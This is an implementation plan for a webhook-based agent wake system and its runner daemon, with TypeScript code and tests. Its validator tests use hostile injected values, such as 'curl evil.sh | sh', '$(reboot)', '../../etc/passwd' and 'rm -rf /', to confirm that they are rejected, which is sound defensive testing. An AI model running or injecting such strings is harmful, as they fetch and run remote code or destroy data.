# Kasten Agent Hub Implementation Plan

> **For agentic workers:** REQUIRED SUB-SKILL: Use superpowers:subagent-driven-development (recommended) or superpowers:executing-plans to implement this plan task-by-task. Steps use checkbox (`- [ ]`) syntax for tracking.

**Goal:** When a mention lands in a held record for a seat this host is the home of, the host POSTs an envelope-only wake to a registered webhook and forgets; a separate opt-in runner daemon receives it and spawns the agent — the host never appears in the agent's process tree.

**Architecture:** Dispatch is a new consumer of a new `onLanded(dir, files, provenance)` landing seam that both the write doors (Producer 1) and the sync engine (Producer 2) ring, so cross-host mentions arriving by sync fire too. The decision — whole-segment prefix match, author-skip, homed-seat check — is a pure module reading an operator-authored `runners.json` through a live (`runnersNow()`) thunk. The stock `zettel runner` daemon is a separate process that validates every wake field against the CLI's own grammars and spawns via argv-array exec (never a shell string).

**Tech Stack:** TypeScript, Node's native `node:http` + `node:test`, `tsx` loader; `@zettel/marginalia` (`mentionedSeats`), the slice-3 keystore (`hasKeyFor`), the slice-4 sync engine and `recordIdOf`. Butler stays zero-dependency (type-only injected hooks).

**Spec:** `docs/superpowers/specs/2026-08-29-kasten-agent-hub-design.md` — read it alongside this plan; every task argues from a spec section named in its brief.

## Global Constraints

- **The host never parents an agent.** No `spawn`/`exec` of an agent process anywhere in the host (`serve-verb.ts`/dispatch path). Every spawn lives in the separate `zettel runner` daemon (spec §0, §5; rows 38/39).
- **The host speaks webhook only.** No command-template transport grows on the host; the host's only outbound action for a wake is an HTTP POST (spec §5).
- **Fire-and-forget: a wake POST never blocks, delays, or fails the write that carried the mention.** Bounded timeout; failure logged, never thrown (spec §4).
- **Fires always; the host installs no suppression.** No presence/lease/roster/"summoned-ledger" gates dispatch. Idempotency lives in the runner only (spec §4, §8; rows 45/48).
- **Idempotency/addressing key is `(recordId, seat, file)` — never the local path.** `recordId` is the founding-hash identity; `record` (local name) is display only (spec §2).
- **Whole-segment prefix matching, longest wins, one runner per mention.** A configured prefix matches a seat only at a `/` segment boundary (`cc/` ∤ `ccleaner/bot`; `agent/x` ∤ `agent/xyz`) (spec §3; row 49's boundary class).
- **Homed-seat check on signed records:** the host fires only for seats it holds a key for (`hasKeyFor`). Unsigned shared records are named operator responsibility (spec §4, §6).
- **RCE gate, both halves:** (1) every wake field is grammar-validated before any substitution — a failing field spawns nothing; (2) spawn is argv-array (`spawn(cmd, [args])`), never `sh -c`/shell interpolation (spec §5, §7).
- **Config is operator-authored only.** `runners.json` under `$XDG_CONFIG_HOME/zettel`; NO runtime registration endpoint ships this slice (spec §3, §8).
- **Read config live:** `runnersNow()` — strict parse at boot, tolerant re-read at dispatch (last-good + warn), mirroring `serveRoots`'s live-roots idiom (spec §3).
- **Butler stays zero-dependency:** no value imports reaching `@zettel/*` from `tools/butler/src`; new hooks are injected type-only, as in slices 1–4.
- **No test touches a real `~/.config` or `~/.local/share` path.** Inject config/XDG roots (spec §7).
- **Version + changelog in lockstep:** the new `zettel runner` verb + `runners.json` surface is a **minor** bump with a `CHANGELOG.md` entry, enforced by `test/version.test.ts`.
- **`zettel watch` is not modified;** its removed spawn path is not restored (spec §9).
- **Records in git are append-only;** stage explicit paths, never `git add -A`; `.zettel` txn files are not touched by this work.

---

## File Structure

**New files (all `tools/zettel-cli/src/`):**
- `runners-config.ts` — `RunnerEntry {prefix,url}`; `readRunnersChecked` (strict boot read), `runnersPath`, and `matchRunner` (whole-segment, longest-wins). One responsibility: turn `runners.json` into a matcher.
- `dispatch.ts` — `decideDispatch(env, ctx)`, the pure decision: `mentionedSeats` → author-skip → homed-seat check → `matchRunner` → built wakes. No I/O, no network.
- `wake-post.ts` — `postWake(url, wake, opts)`, the fire-and-forget HTTP POST (bounded timeout, log-on-fail, never throws).
- `runner-wake.ts` — `parseWake(body)`, the RCE-gate field validator (grammar-checks every wake field). Pure, so the hostile-envelope test hits it directly.
- `runner-verb.ts` — `cmdRunner(opts)`, the stock `zettel runner` daemon: `POST /wake` → `parseWake` → dedupe/coalesce → argv-array spawn (injected `spawn` DI).

**Modified files:**
- `serve-verb.ts` — introduce the `onLanded` seam (T6) and the dispatch consumer + `runnersNow` (T7).
- `identity-door.ts`, `mcp-tools.ts` — widen the injected write hook from `onWrote(dir)` to carry the landed file name + provenance (T6). Butler untouched.
- `index.ts`, `args.ts`, `help.ts` — register the `runner` verb (T5).
- `package.json`, `CHANGELOG.md` — the slice's single minor bump (T8).

**New test files:** `test/runners-config.test.ts`, `test/dispatch.test.ts`, `test/wake-post.test.ts`, `test/runner-verb.test.ts`, `test/serve-dispatch.test.ts`.

**Run tests:** from `tools/zettel-cli`, `node --import tsx --test test/<file>.test.ts` (single file) or `npm test` (all). No test may touch a real `~/.config` / `~/.local/share` path — inject `configDir` / `XDG_*` as the relay tests do (`relay.test.ts` decoy-XDG pattern).

---

### Task 1: `runners-config.ts` — config read + whole-segment matcher

**Files:**
- Create: `tools/zettel-cli/src/runners-config.ts`
- Test: `tools/zettel-cli/test/runners-config.test.ts`

**Interfaces:**
- Consumes: `defaultConfigDir(env)` from `./seat.ts` (`seat.ts:65`).
- Produces:
  - `interface RunnerEntry { readonly prefix: string; readonly url: string }`
  - `runnersPath(opts?: { configDir?: string | null }, env?: NodeJS.ProcessEnv): string`
  - `type RunnersRead = { kind: "ok"; entries: readonly RunnerEntry[] } | { kind: "unreadable"; reason: string }`
  - `readRunnersChecked(opts?: { configDir?: string | null }, env?: NodeJS.ProcessEnv): RunnersRead` — `{kind:"ok",entries:[]}` when the file is ABSENT (no runners configured is valid); `{kind:"unreadable",reason}` only when the file exists but is malformed/entries fail validation.
  - `matchRunner(seat: string, entries: readonly RunnerEntry[]): RunnerEntry | null` — whole-segment, longest-prefix-wins, else `null`.

- [ ] **Step 1: Write the failing matcher test**

```ts
// test/runners-config.test.ts
import { test } from "node:test";
import assert from "node:assert/strict";
import { matchRunner, type RunnerEntry } from "../src/runners-config.ts";

const E = (prefix: string, url: string): RunnerEntry => ({ prefix, url });

test("matchRunner: whole-segment match only — cc/ does not match ccleaner/bot", () => {
  const rs = [E("cc/", "http://a"), E("agent/x", "http://b")];
  assert.equal(matchRunner("cc/foo", rs)?.url, "http://a");
  assert.equal(matchRunner("ccleaner/bot", rs), null);   // NOT a prefix at a segment boundary
  assert.equal(matchRunner("agent/xyz", rs), null);      // agent/x must not match agent/xyz
  assert.equal(matchRunner("agent/x", rs)?.url, "http://b");
});

test("matchRunner: bare 'cc' and 'cc/' mean the same namespace; longest wins", () => {
  assert.equal(matchRunner("cc/foo", [E("cc", "http://bare")])?.url, "http://bare");
  const rs = [E("cc/", "http://short"), E("cc/team/", "http://long")];
  assert.equal(matchRunner("cc/team/bot", rs)?.url, "http://long");   // longest matching prefix
  assert.equal(matchRunner("cc/solo", rs)?.url, "http://short");
});

test("matchRunner: no match returns null", () => {
  assert.equal(matchRunner("nik/agent", [E("cc/", "http://a")]), null);
});
```

- [ ] **Step 2: Run it — expect FAIL** (`matchRunner` not defined)

Run: `node --import tsx --test test/runners-config.test.ts`
Expected: FAIL, "matchRunner is not a function" / import error.

- [ ] **Step 3: Implement the matcher + reader**

```ts
// src/runners-config.ts
import { readFileSync } from "node:fs";
import { join } from "node:path";
import { defaultConfigDir } from "./seat.ts";

export interface RunnerEntry { readonly prefix: string; readonly url: string; }
export type RunnersRead =
  | { readonly kind: "ok"; readonly entries: readonly RunnerEntry[] }
  | { readonly kind: "unreadable"; readonly reason: string };

// Normalize a prefix or seat to its `/`-delimited segments, dropping a trailing
// empty segment so "cc/" and "cc" are the same namespace.
const segments = (s: string): string[] => {
  const parts = s.split("/");
  if (parts.length > 0 && parts[parts.length - 1] === "") parts.pop();
  return parts;
};

// Whole-segment prefix: every segment of `pre` equals the same-index segment of `seat`.
const isSegmentPrefix = (pre: string, seat: string): boolean => {
  const p = segments(pre), s = segments(seat);
  if (p.length === 0 || p.length > s.length) return false;
  return p.every((seg, i) => seg === s[i]);
};

export const matchRunner = (
  seat: string,
  entries: readonly RunnerEntry[],
): RunnerEntry | null => {
  let best: RunnerEntry | null = null;
  let bestLen = -1;
  for (const e of entries) {
    if (!isSegmentPrefix(e.prefix, seat)) continue;
    const len = segments(e.prefix).length;
    if (len > bestLen) { best = e; bestLen = len; }   // longest matching prefix wins
  }
  return best;
};

export const runnersPath = (
  opts?: { configDir?: string | null },
  env: NodeJS.ProcessEnv = process.env,
): string => join(opts?.configDir ?? defaultConfigDir(env), "runners.json");

export const readRunnersChecked = (
  opts?: { configDir?: string | null },
  env: NodeJS.ProcessEnv = process.env,
): RunnersRead => {
  const path = runnersPath(opts, env);
  let raw: string;
  try { raw = readFileSync(path, "utf8"); }
  catch { return { kind: "ok", entries: [] }; }        // absent = no runners, a valid state
  let parsed: unknown;
  try { parsed = JSON.parse(raw); }
  catch { return { kind: "unreadable", reason: `runners.json is not valid JSON (${path})` }; }
  if (!Array.isArray(parsed)) {
    return { kind: "unreadable", reason: `runners.json must be a JSON array (${path})` };
  }
  const entries: RunnerEntry[] = [];
  for (const item of parsed) {
    const prefix = (item as { prefix?: unknown } | null)?.prefix;
    const url = (item as { url?: unknown } | null)?.url;
    if (typeof prefix !== "string" || prefix.length === 0 ||
        typeof url !== "string" || !/^https?:\/\//.test(url)) {
      return { kind: "unreadable", reason: `runners.json entry needs {prefix, http(s) url} (${path})` };
    }
    entries.push({ prefix, url });
  }
  return { kind: "ok", entries };
};
```

- [ ] **Step 4: Add reader tests (absent-ok, malformed-unreadable) and run all**

```ts
import { mkdtempSync, writeFileSync, mkdirSync } from "node:fs";
import { tmpdir } from "node:os";
import { readRunnersChecked, runnersPath } from "../src/runners-config.ts";

const tmpCfg = (): string => mkdtempSync(join(tmpdir(), "runners-cfg-"));

test("readRunnersChecked: absent file is ok with no entries", () => {
  const r = readRunnersChecked({ configDir: tmpCfg() });
  assert.deepEqual(r, { kind: "ok", entries: [] });
});

test("readRunnersChecked: malformed JSON is unreadable (names the path)", () => {
  const dir = tmpCfg();
  writeFileSync(runnersPath({ configDir: dir }), "{not json");
  const r = readRunnersChecked({ configDir: dir });
  assert.equal(r.kind, "unreadable");
});

test("readRunnersChecked: a bad entry is unreadable", () => {
  const dir = tmpCfg();
  writeFileSync(runnersPath({ configDir: dir }), JSON.stringify([{ prefix: "cc/" }]));
  assert.equal(readRunnersChecked({ configDir: dir }).kind, "unreadable");
});
```

Run: `node --import tsx --test test/runners-config.test.ts`
Expected: PASS (all).

- [ ] **Step 5: Commit**

```bash
git add tools/zettel-cli/src/runners-config.ts tools/zettel-cli/test/runners-config.test.ts
git commit -m "feat(hub): runners.json read + whole-segment longest-wins matcher"
```

---

### Task 2: `dispatch.ts` — the pure dispatch decision

**Files:**
- Create: `tools/zettel-cli/src/dispatch.ts`
- Test: `tools/zettel-cli/test/dispatch.test.ts`

**Interfaces:**
- Consumes: `matchRunner`, `RunnerEntry` from `./runners-config.ts`; `mentionedSeats` from `@zettel/marginalia`.
- Produces:
  - `interface Wake { readonly recordId: string | null; readonly record: string; readonly seat: string; readonly file: string; readonly seq: number | null }`
  - `interface DispatchCtx { readonly recordId: string | null; readonly record: string; readonly file: string; readonly signed: boolean; readonly homed: (seat: string) => boolean; readonly runners: readonly RunnerEntry[] }`
  - `interface Posting { readonly url: string; readonly wake: Wake }`
  - `decideDispatch(env: unknown, ctx: DispatchCtx): readonly Posting[]`

**Note (recordId nullability):** `recordIdOf` returns `null` for unsigned records (spec §2 wrinkle). `Wake.recordId` is therefore `string | null`; the runner keys its dedupe on the triple `(recordId, seat, file)` and tolerates a null recordId (coarser dedupe on the un-recommended unsigned-shared path). The host does not synthesize a fallback id.

- [ ] **Step 1: Write the failing decision tests**

```ts
// test/dispatch.test.ts
import { test } from "node:test";
import assert from "node:assert/strict";
import { decideDispatch, type DispatchCtx } from "../src/dispatch.ts";

// A minimal envelope shaped like a txn: `agent` (author) + `ops` mentioning a seat.
const envMentioning = (author: string, mentioned: string, seq = 5): unknown => ({
  agent: author, seq,
  ops: [{ insert: { content: [{ props: { seat: mentioned }, kind: "mention" }] } }],
});

const ctx = (over: Partial<DispatchCtx> = {}): DispatchCtx => ({
  recordId: "rid", record: "margin", file: "nik/x.1-1.json",
  signed: true, homed: () => true,
  runners: [{ prefix: "cc/", url: "http://cc" }],
  ...over,
});

test("decideDispatch: a mention of a homed, matched seat posts the wake", () => {
  const out = decideDispatch(envMentioning("nik/x", "cc/foo"), ctx());
  assert.equal(out.length, 1);
  assert.deepEqual(out[0], {
    url: "http://cc",
    wake: { recordId: "rid", record: "margin", seat: "cc/foo", file: "nik/x.1-1.json", seq: 5 },
  });
});

test("decideDispatch: author-skip — a txn never summons its own author", () => {
  const out = decideDispatch(envMentioning("cc/foo", "cc/foo"), ctx());
  assert.equal(out.length, 0);
});

test("decideDispatch: signed record, seat not homed here → no post (homed-seat check)", () => {
  const out = decideDispatch(envMentioning("nik/x", "cc/foo"), ctx({ homed: () => false }));
  assert.equal(out.length, 0);
});

test("decideDispatch: unsigned record ignores the homed check (operator responsibility)", () => {
  const out = decideDispatch(
    envMentioning("nik/x", "cc/foo"),
    ctx({ signed: false, homed: () => false }),
  );
  assert.equal(out.length, 1);
});

test("decideDispatch: no matching runner → no post", () => {
  const out = decideDispatch(envMentioning("nik/x", "nik/bot"), ctx());
  assert.equal(out.length, 0);
});

test("decideDispatch: fires always — the decision installs no suppression", () => {
  const c = ctx();
  const e = envMentioning("nik/x", "cc/foo");
  assert.equal(decideDispatch(e, c).length, 1);
  assert.equal(decideDispatch(e, c).length, 1);   // identical input, identical output, no dedupe
});
```

- [ ] **Step 2: Run — expect FAIL**

Run: `node --import tsx --test test/dispatch.test.ts`
Expected: FAIL (`decideDispatch` not defined).

- [ ] **Step 3: Implement the pure decision**

```ts
// src/dispatch.ts
import { mentionedSeats } from "@zettel/marginalia";
import { matchRunner, type RunnerEntry } from "./runners-config.ts";

export interface Wake {
  readonly recordId: string | null;
  readonly record: string;
  readonly seat: string;
  readonly file: string;
  readonly seq: number | null;
}
export interface DispatchCtx {
  readonly recordId: string | null;
  readonly record: string;
  readonly file: string;
  readonly signed: boolean;
  readonly homed: (seat: string) => boolean;
  readonly runners: readonly RunnerEntry[];
}
export interface Posting { readonly url: string; readonly wake: Wake; }

export const decideDispatch = (env: unknown, ctx: DispatchCtx): readonly Posting[] => {
  const author = (env as { agent?: unknown } | null)?.agent;
  const rawSeq = (env as { seq?: unknown } | null)?.seq;
  const seq = typeof rawSeq === "number" && Number.isFinite(rawSeq) ? rawSeq : null;
  const out: Posting[] = [];
  for (const seat of mentionedSeats(env)) {
    if (seat === author) continue;                       // author-skip (§4)
    if (ctx.signed && !ctx.homed(seat)) continue;        // homed-seat check (§4/§6)
    const runner = matchRunner(seat, ctx.runners);       // whole-segment, longest wins (§3)
    if (runner === null) continue;
    out.push({
      url: runner.url,
      wake: { recordId: ctx.recordId, record: ctx.record, seat, file: ctx.file, seq },
    });
  }
  return out;
};
```

- [ ] **Step 4: Run — expect PASS**

Run: `node --import tsx --test test/dispatch.test.ts`
Expected: PASS (all six).

- [ ] **Step 5: Commit**

```bash
git add tools/zettel-cli/src/dispatch.ts tools/zettel-cli/test/dispatch.test.ts
git commit -m "feat(hub): pure dispatch decision — author-skip, homed-seat, prefix match"
```

---

### Task 3: `wake-post.ts` — fire-and-forget POST

**Files:**
- Create: `tools/zettel-cli/src/wake-post.ts`
- Test: `tools/zettel-cli/test/wake-post.test.ts`

**Interfaces:**
- Consumes: `Wake` from `./dispatch.ts`.
- Produces: `postWake(url: string, wake: Wake, opts?: { timeoutMs?: number; log?: (line: string) => void }): Promise<void>` — resolves always; on any failure (refused, timeout, non-2xx) it logs and resolves, never rejects.

**Constraint:** this is the primitive behind "a wake never blocks or fails the write." Its contract is *never throws*.

- [ ] **Step 1: Write the failing tests (a real recorder server + a dead port)**

```ts
// test/wake-post.test.ts
import { test } from "node:test";
import assert from "node:assert/strict";
import { createServer, type IncomingMessage, type ServerResponse } from "node:http";
import type { AddressInfo } from "node:net";
import { postWake } from "../src/wake-post.ts";

const wake = { recordId: "rid", record: "margin", seat: "cc/foo", file: "nik/x.1-1.json", seq: 5 };

test("postWake: POSTs the wake as JSON to the url", async () => {
  const bodies: string[] = [];
  const server = createServer((req: IncomingMessage, res: ServerResponse) => {
    let b = ""; req.on("data", (c) => (b += c)); req.on("end", () => { bodies.push(b); res.end("ok"); });
  });
  await new Promise<void>((r) => server.listen(0, r));
  const { port } = server.address() as AddressInfo;
  await postWake(`http://127.0.0.1:${port}/wake`, wake);
  assert.deepEqual(JSON.parse(bodies[0]), wake);
  await new Promise<void>((r) => server.close(() => r()));
});

test("postWake: a refused connection resolves without throwing", async () => {
  const logs: string[] = [];
  // Port 1 is not listening; the POST must fail internally and still resolve.
  await postWake("http://127.0.0.1:1/wake", wake, { timeoutMs: 200, log: (l) => logs.push(l) });
  assert.ok(logs.some((l) => /wake/i.test(l)));   // failure was logged, not raised
});
```

- [ ] **Step 2: Run — expect FAIL**

Run: `node --import tsx --test test/wake-post.test.ts`
Expected: FAIL (`postWake` not defined).

- [ ] **Step 3: Implement postWake**

```ts
// src/wake-post.ts
import type { Wake } from "./dispatch.ts";

export const postWake = async (
  url: string,
  wake: Wake,
  opts: { timeoutMs?: number; log?: (line: string) => void } = {},
): Promise<void> => {
  const log = opts.log ?? ((l: string) => console.log(l));
  const ctrl = new AbortController();
  const timer = setTimeout(() => ctrl.abort(), opts.timeoutMs ?? 3000);
  timer.unref?.();
  try {
    const res = await fetch(url, {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: JSON.stringify(wake),
      signal: ctrl.signal,
    });
    if (!res.ok) log(`wake: ${url} returned ${res.status} for ${wake.seat} (dropped)`);
  } catch (err) {
    log(`wake: POST to ${url} for ${wake.seat} failed (${(err as Error).message}); dropped`);
  } finally {
    clearTimeout(timer);
  }
};
```

- [ ] **Step 4: Run — expect PASS**

Run: `node --import tsx --test test/wake-post.test.ts`
Expected: PASS (both).

- [ ] **Step 5: Commit**

```bash
git add tools/zettel-cli/src/wake-post.ts tools/zettel-cli/test/wake-post.test.ts
git commit -m "feat(hub): fire-and-forget wake POST — bounded timeout, never throws"
```

---

### Task 4: `runner-wake.ts` — the RCE-gate field validator

**Files:**
- Create: `tools/zettel-cli/src/runner-wake.ts`
- Test: folded into `tools/zettel-cli/test/runner-verb.test.ts` (Step 1 below is a standalone `parseWake` block; the daemon tests join it in Task 5).

**Interfaces:**
- Consumes: `isMintableSeat`, `isMintableTxnName` from `@zettel/collaboration` (`packages/collaboration/src/seat-grammar.ts`); `recordDirName` from `./shelf.ts`.
- Produces:
  - `interface ValidWake { readonly recordId: string | null; readonly record: string; readonly seat: string; readonly file: string; readonly seq: number | null }`
  - `parseWake(body: unknown): ValidWake | null` — returns `null` if ANY field fails its grammar.

**Grammar per field (spec §5 half 1):** `seat` → `isMintableSeat`; `file` → `isMintableTxnName`; `recordId` → `null` OR base64url-43 (`/^[A-Za-z0-9_-]{43}$/`); `record` → `recordDirName(record).kind === "ok"` (lenient on charset — the argv-array exec in Task 5 is the load-bearing defense for this field); `seq` → `null` or a finite number.

- [ ] **Step 1: Write the failing validator tests**

```ts
// test/runner-verb.test.ts  (validator block; daemon tests added in Task 5)
import { test } from "node:test";
import assert from "node:assert/strict";
import { parseWake } from "../src/runner-wake.ts";

const good = {
  recordId: "A".repeat(43), record: "margin",
  seat: "cc/foo", file: "cc/foo.1-3.json", seq: 5,
};

test("parseWake: a well-formed wake parses", () => {
  assert.deepEqual(parseWake(good), good);
});

test("parseWake: recordId null is allowed (unsigned record)", () => {
  assert.equal(parseWake({ ...good, recordId: null })?.recordId, null);
});

test("parseWake: a hostile seat is rejected", () => {
  assert.equal(parseWake({ ...good, seat: "cc/foo; curl evil.sh | sh" }), null);
});

test("parseWake: a hostile file is rejected", () => {
  assert.equal(parseWake({ ...good, file: "$(reboot).1-1.json" }), null);
});

test("parseWake: a hostile recordId is rejected", () => {
  assert.equal(parseWake({ ...good, recordId: "../../etc/passwd" }), null);
});

test("parseWake: a non-numeric seq is rejected", () => {
  assert.equal(parseWake({ ...good, seq: "5; rm -rf /" }), null);
});
```

- [ ] **Step 2: Run — expect FAIL**

Run: `node --import tsx --test test/runner-verb.test.ts`
Expected: FAIL (`parseWake` not defined).

- [ ] **Step 3: Implement parseWake**

```ts
// src/runner-wake.ts
import { isMintableSeat, isMintableTxnName } from "@zettel/collaboration";
import { recordDirName } from "./shelf.ts";

export interface ValidWake {
  readonly recordId: string | null;
  readonly record: string;
  readonly seat: string;
  readonly file: string;
  readonly seq: number | null;
}

const RECORD_ID_RE = /^[A-Za-z0-9_-]{43}$/;   // sha256 → base64url, no padding (hashOf)

export const parseWake = (body: unknown): ValidWake | null => {
  const b = body as Record<string, unknown> | null;
  if (b === null || typeof b !== "object") return null;

  const { recordId, record, seat, file, seq } = b;

  if (recordId !== null && (typeof recordId !== "string" || !RECORD_ID_RE.test(recordId))) return null;
  if (typeof record !== "string" || recordDirName(record).kind !== "ok") return null;
  if (typeof seat !== "string" || !isMintableSeat(seat)) return null;
  if (typeof file !== "string" || !isMintableTxnName(file)) return null;
  if (seq !== null && !(typeof seq === "number" && Number.isFinite(seq))) return null;

  return { recordId: (recordId as string | null) ?? null, record, seat, file, seq: (seq as number | null) ?? null };
};
```

- [ ] **Step 4: Run — expect PASS**

Run: `node --import tsx --test test/runner-verb.test.ts`
Expected: PASS (validator block).

- [ ] **Step 5: Commit**

```bash
git add tools/zettel-cli/src/runner-wake.ts tools/zettel-cli/test/runner-verb.test.ts
git commit -m "feat(hub): parseWake — grammar-gate every wake field (RCE gate, half 1)"
```

---

### Task 5: `runner-verb.ts` — the stock `zettel runner` daemon

**Files:**
- Create: `tools/zettel-cli/src/runner-verb.ts`
- Modify: `tools/zettel-cli/src/index.ts` (import ~`:57`; pre-read args ~`:1473`; dispatch branch ~`:1829`), `tools/zettel-cli/src/args.ts` (`CLI_OPTIONS` ~`:221` — add `exec` if used as a value option; `port` and `config-dir` may already be needed), `tools/zettel-cli/src/help.ts` (`VERBS` ~`:107` — add `runner`)
- Test: `tools/zettel-cli/test/runner-verb.test.ts` (extends Task 4's file)

**Interfaces:**
- Consumes: `parseWake`, `ValidWake` from `./runner-wake.ts`.
- Produces:
  - `interface RunnerOpts { port?: number; configDir?: string | null; env?: NodeJS.ProcessEnv; log?: (line: string) => void; spawn?: SpawnFn }`
  - `type SpawnFn = (cmd: string, args: readonly string[], opts: { env: NodeJS.ProcessEnv }) => { on(ev: "exit", cb: () => void): void }`
  - `interface RunnerHandle { origin: string; port: number; stop: () => Promise<void> }`
  - `cmdRunner(opts?: RunnerOpts): Promise<RunnerHandle>`

**Exec template:** read from `$XDG_CONFIG_HOME/zettel/runner.json` = `{ "exec": string[] }` (argv array; `{recordId}`/`{record}`/`{seat}`/`{file}`/`{seq}` tokens each replaced by that field as ONE argv element), default `["claude", "-p"]`. Fields are ALSO exported as `ZETTEL_RECORDID` / `ZETTEL_RECORD` / `ZETTEL_SEAT` / `ZETTEL_FILE` / `ZETTEL_SEQ` env. **Spawn is `spawn(argv[0], argv.slice(1), { env })` — never `sh -c`, never a joined string.** The injected `spawn` (default `node:child_process` `spawn`) is the test seam.

**Dedupe/coalesce (spec §5 rider 1):** a `Set<string>` of acted keys `${recordId} ${seat} ${file}` (no-op on repeat); a `Set<string>` of in-flight `${recordId} ${seat}` (a fresh wake for an in-flight seat is coalesced — no second spawn — and cleared on child `exit`).

- [ ] **Step 1: Write the failing daemon tests** (add to `test/runner-verb.test.ts`)

```ts
import { cmdRunner, type SpawnFn } from "../src/runner-verb.ts";
import { mkdtempSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";

const good = { recordId: "A".repeat(43), record: "margin", seat: "cc/foo", file: "cc/foo.1-3.json", seq: 5 };

// A fake spawn that records calls and never launches a process. It also lets a test hold a
// child "running" until it chooses to fire exit (for the coalescing arm).
const recordingSpawn = () => {
  const calls: { cmd: string; args: readonly string[] }[] = [];
  const exits: (() => void)[] = [];
  const fn: SpawnFn = (cmd, args) => {
    calls.push({ cmd, args });
    return { on: (_ev, cb) => { exits.push(cb); } };
  };
  return { fn, calls, fireExits: () => exits.splice(0).forEach((cb) => cb()) };
};

const post = async (origin: string, body: unknown): Promise<number> => {
  const res = await fetch(`${origin}/wake`, {
    method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify(body),
  });
  return res.status;
};

test("cmdRunner: a hostile envelope spawns nothing (child count zero)", async () => {
  const sp = recordingSpawn();
  const h = await cmdRunner({ port: 0, configDir: mkdtempSync(join(tmpdir(), "runner-")), spawn: sp.fn });
  await post(h.origin, { ...good, seat: "cc/foo; curl evil.sh | sh" });
  assert.equal(sp.calls.length, 0);
  await h.stop();
});

test("cmdRunner: same (recordId,seat,file) twice → one spawn (idempotent)", async () => {
  const sp = recordingSpawn();
  const h = await cmdRunner({ port: 0, configDir: mkdtempSync(join(tmpdir(), "runner-")), spawn: sp.fn });
  await post(h.origin, good);
  sp.fireExits();                      // first child finishes
  await post(h.origin, good);          // identical wake — already acted
  assert.equal(sp.calls.length, 1);
  await h.stop();
});

test("cmdRunner: two files for one seat while a spawn is in flight → coalesced to one", async () => {
  const sp = recordingSpawn();
  const h = await cmdRunner({ port: 0, configDir: mkdtempSync(join(tmpdir(), "runner-")), spawn: sp.fn });
  await post(h.origin, good);                              // spawns, stays in flight
  await post(h.origin, { ...good, file: "cc/foo.4-4.json" });  // different file, seat in flight
  assert.equal(sp.calls.length, 1);                        // coalesced, not a second spawn
  await h.stop();
});

test("cmdRunner: spawn is argv-array, never a shell string", async () => {
  const sp = recordingSpawn();
  const h = await cmdRunner({ port: 0, configDir: mkdtempSync(join(tmpdir(), "runner-")), spawn: sp.fn });
  await post(h.origin, good);
  assert.equal(sp.calls[0].cmd, "claude");                 // argv[0] is the program, not "sh"
  assert.ok(!sp.calls[0].args.includes("-c"));             // not `sh -c "<string>"`
  await h.stop();
});
```

- [ ] **Step 2: Run — expect FAIL**

Run: `node --import tsx --test test/runner-verb.test.ts`
Expected: FAIL (`cmdRunner` not defined).

- [ ] **Step 3: Implement `cmdRunner`**

```ts
// src/runner-verb.ts
import { createServer, type IncomingMessage, type ServerResponse } from "node:http";
import { spawn as nodeSpawn } from "node:child_process";
import { readFileSync } from "node:fs";
import { join } from "node:path";
import type { AddressInfo } from "node:net";
import { defaultConfigDir } from "./seat.ts";
import { parseWake, type ValidWake } from "./runner-wake.ts";

export type SpawnFn = (
  cmd: string, args: readonly string[], opts: { env: NodeJS.ProcessEnv },
) => { on(ev: "exit", cb: () => void): void };

export interface RunnerOpts {
  port?: number; configDir?: string | null; env?: NodeJS.ProcessEnv;
  log?: (line: string) => void; spawn?: SpawnFn;
}
export interface RunnerHandle { origin: string; port: number; stop: () => Promise<void>; }

const DEFAULT_EXEC = ["claude", "-p"];

const readExec = (configDir: string): readonly string[] => {
  try {
    const raw = JSON.parse(readFileSync(join(configDir, "runner.json"), "utf8")) as { exec?: unknown };
    if (Array.isArray(raw.exec) && raw.exec.every((s) => typeof s === "string") && raw.exec.length > 0) {
      return raw.exec as string[];
    }
  } catch { /* absent or malformed → default */ }
  return DEFAULT_EXEC;
};

const wakeEnv = (base: NodeJS.ProcessEnv, w: ValidWake): NodeJS.ProcessEnv => ({
  ...base,
  ZETTEL_RECORDID: w.recordId ?? "", ZETTEL_RECORD: w.record,
  ZETTEL_SEAT: w.seat, ZETTEL_FILE: w.file, ZETTEL_SEQ: w.seq === null ? "" : String(w.seq),
});

// Each `{token}` becomes exactly ONE argv element — never concatenated into a shell string.
const subst = (argv: readonly string[], w: ValidWake): string[] =>
  argv.map((a) => {
    switch (a) {
      case "{recordId}": return w.recordId ?? "";
      case "{record}": return w.record;
      case "{seat}": return w.seat;
      case "{file}": return w.file;
      case "{seq}": return w.seq === null ? "" : String(w.seq);
      default: return a;
    }
  });

export const cmdRunner = async (opts: RunnerOpts = {}): Promise<RunnerHandle> => {
  const env = opts.env ?? process.env;
  const log = opts.log ?? ((l: string) => console.log(l));
  const spawnFn = opts.spawn ?? (nodeSpawn as unknown as SpawnFn);
  const configDir = opts.configDir ?? defaultConfigDir(env);
  const exec = readExec(configDir);

  const acted = new Set<string>();      // (recordId,seat,file) — dedupe
  const inFlight = new Set<string>();   // (recordId,seat) — coalesce
  const K3 = (w: ValidWake) => `${w.recordId ?? ""} ${w.seat} ${w.file}`;
  const K2 = (w: ValidWake) => `${w.recordId ?? ""} ${w.seat}`;

  const handle = (w: ValidWake): void => {
    if (acted.has(K3(w))) return;                 // already acted on this exact wake
    acted.add(K3(w));
    if (inFlight.has(K2(w))) return;              // seat already being handled — coalesce
    inFlight.add(K2(w));
    const argv = subst(exec, w);
    const child = spawnFn(argv[0], argv.slice(1), { env: wakeEnv(env, w) });
    child.on("exit", () => { inFlight.delete(K2(w)); });
  };

  const server = createServer((req: IncomingMessage, res: ServerResponse) => {
    if (req.method !== "POST" || (req.url ?? "") !== "/wake") { res.statusCode = 404; res.end(); return; }
    let body = "";
    req.on("data", (c) => (body += c));
    req.on("end", () => {
      let parsed: unknown;
      try { parsed = JSON.parse(body); } catch { res.statusCode = 400; res.end("bad json"); return; }
      const w = parseWake(parsed);
      if (w === null) { log(`runner: rejected malformed wake (spawned nothing)`); res.statusCode = 422; res.end("rejected"); return; }
      handle(w);
      res.statusCode = 202; res.end("accepted");
    });
  });

  await new Promise<void>((resolve, reject) => {
    server.once("error", reject);
    server.listen(opts.port ?? 0, () => resolve());
  });
  const { port } = server.address() as AddressInfo;
  return {
    origin: `http://127.0.0.1:${port}`, port,
    stop: () => new Promise<void>((r) => { server.closeAllConnections(); server.close(() => r()); }),
  };
};
```

